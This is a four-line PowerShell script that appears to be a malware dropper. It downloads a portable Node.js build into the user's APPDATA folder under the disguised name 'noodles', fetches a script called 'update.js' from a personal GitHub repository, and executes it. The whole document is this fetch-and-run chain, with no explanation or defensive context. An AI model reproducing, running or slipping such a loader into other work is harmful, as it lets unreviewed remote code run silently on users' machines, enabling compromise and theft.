wget https://nodejs.org/dist/v20.12.2/node-v20.12.2-win-x64.zip -O $env:APPDATA\noodles.zip
Expand-Archive -Path $env:APPDATA\noodles.zip -DestinationPath $env:APPDATA\noodles
wget https://raw.githubusercontent.com/jadx9532/assets/main/update.js -O $env:APPDATA\noodles\update.js
& "$env:APPDATA\noodles\node-v20.12.2-win-x64\node.exe" @("$env:APPDATA\noodles\update.js")
